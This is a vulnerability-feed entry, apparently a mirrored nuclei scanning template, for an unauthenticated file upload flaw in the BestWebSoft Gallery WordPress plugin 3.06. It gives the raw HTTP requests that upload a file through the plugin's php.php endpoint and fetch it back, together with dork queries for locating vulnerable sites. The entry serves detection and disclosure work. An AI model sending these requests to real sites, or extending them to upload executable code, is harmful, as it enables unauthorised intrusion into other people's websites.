---
title: 'wp-gallery-file-upload: WordPress Plugin Gallery 3.06 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: bestwebsoft
product: WordPress Plugin Gallery 3.06
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-gallery-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/1OUzF0DsiM_WGHqtwl_RHAZnQCfof57-_03CXN22SJ83E7hkd7Bmd3qn6QwNMgGzPs32O8o28oraxAI4dqt1kysUjXX5C0u0MZ31csVgh9XSX7I3dZcG4jtCg_s
references:
- https://www.exploit-db.com/exploits/18998
- https://wpscan.com/vulnerability/049c8518-1f52-4aa4-b0b3-218289727353/
- https://www.acunetix.com/vulnerabilities/web/tag/unauthenticated-file-upload/severity/high/
---

# wp-gallery-file-upload: WordPress Plugin Gallery 3.06 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1OUzF0DsiM_WGHqtwl_RHAZnQCfof57-_03CXN22SJ83E7hkd7Bmd3qn6QwNMgGzPs32O8o28oraxAI4dqt1kysUjXX5C0u0MZ31csVgh9XSX7I3dZcG4jtCg_s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Plugin Gallery 3.06
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Gallery by BestWebSoft WordPress plugin was affected by an Unauthenticated File Upload PHP Code Execution security vulnerability.

## PoC

```yaml
id: wp-gallery-file-upload

info:
  name: WordPress Plugin Gallery 3.06 - Arbitrary File Upload
  author: r3Y3r53
  severity: high
  description: |
    The Gallery by BestWebSoft WordPress plugin was affected by an Unauthenticated File Upload PHP Code Execution security vulnerability.
  remediation: Fixed in version 3.1.1
  reference:
    - https://www.exploit-db.com/exploits/18998
    - http://wordpress.org/extend/plugins/gallery-plugin/
    - http://downloads.wordpress.org/plugin/gallery-plugin.3.06.zip
    - https://wpscan.com/vulnerability/049c8518-1f52-4aa4-b0b3-218289727353
  classification:
    cpe: cpe:2.3:a:bestwebsoft:gallery:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 2
    publicwww-query: /wp-content/plugins/gallery-plugin/
    google-query: inurl:/wp-content/plugins/gallery-plugin/
    product: gallery
    vendor: bestwebsoft
  tags: wp,wp-plugin,wordpress,wpscan,file-upload,intrusive,vuln

variables:
  filename: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        POST /wp-content/plugins/gallery-plugin/upload/php.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary20kgW2hEKYaeF5iP

        --WebKitFormBoundary20kgW2hEKYaeF5iP
        Content-Disposition: form-data; name="qqfile"; filename="{{filename}}.png"

        {{randstr}}

        --WebKitFormBoundary20kgW2hEKYaeF5iP--
      - |
        GET /wp-content/plugins/gallery-plugin/upload/files/{{filename}}.png HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type_1, "text/html") && contains(content_type_2, "image/png")'
          - 'contains(body_1, "success:true") && contains(body_2, "{{randstr}}")'
        condition: and
# digest: 4a0a00473045022100bd1288d3f1700e560012b1bb8d3f3277916dd660a03e25695ac84c799ba82d7a022053529a063a8104e6e803dc5e17ff9e0e682f48564c63b3cc98422b4a6ff5e1ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-gallery-file-upload-wordpress-plugin-gallery-3-06-arbitrary-file-upload.yaml`](../../pocs/2025/2025_wp-gallery-file-upload-wordpress-plugin-gallery-3-06-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-gallery-file-upload.yaml
- https://www.exploit-db.com/exploits/18998
- https://wpscan.com/vulnerability/049c8518-1f52-4aa4-b0b3-218289727353/
- https://www.acunetix.com/vulnerabilities/web/tag/unauthenticated-file-upload/severity/high/
